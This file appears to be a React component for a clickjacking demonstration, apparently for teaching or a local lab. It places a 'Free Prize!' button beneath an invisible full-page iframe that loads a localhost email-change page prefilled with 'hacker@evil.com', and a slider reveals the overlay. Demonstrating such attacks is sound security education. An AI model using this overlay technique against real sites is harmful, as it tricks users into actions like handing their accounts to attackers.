"use client";
import { useState } from "react";
import Box from "@mui/material/Box";
import Button from "@mui/material/Button";
import Slider from "@mui/material/Slider";

export default function Clickjacking() {
  const [opacity, setOpacity] = useState(0.0);

  const handleChange = (_event: Event, newValue: number) => {
    setOpacity(newValue);
  };

  return (
    <Box
      sx={{
        display: "flex",
        flexDirection: "column",
        justifyContent: "center",
        alignItems: "center",
        height: "100vh",
        width: "100%",
      }}
    >
      <Box
        sx={{
          display: "flex",
          flexDirection: "column",
          justifyContent: "center",
          alignItems: "center",
          gap: 5,
          padding: 2,
          borderRadius: 2,
          boxShadow: 3,
          width: "80%",
          maxWidth: 400,
        }}
      >
        <h1>Clickjacking Demo</h1>
        <Slider
          onChange={handleChange}
          valueLabelDisplay="auto"
          min={0}
          max={1}
          step={0.1}
          shiftStep={0.1}
          value={opacity}
          sx={{
            zIndex: 1,
            opacity: 1 - opacity,
          }}
        />
        <Button variant="outlined" sx={{ pointerEvents: "none" }}>
          Free Prize!
        </Button>
      </Box>
      <iframe
        src="http://localhost:3000/email?email=hacker@evil.com"
        title="Clickjacking Example"
        style={{
          position: "absolute",
          top: 0,
          left: 0,
          width: "100%",
          height: "100%",
          opacity: opacity,
        }}
      />
    </Box>
  );
}
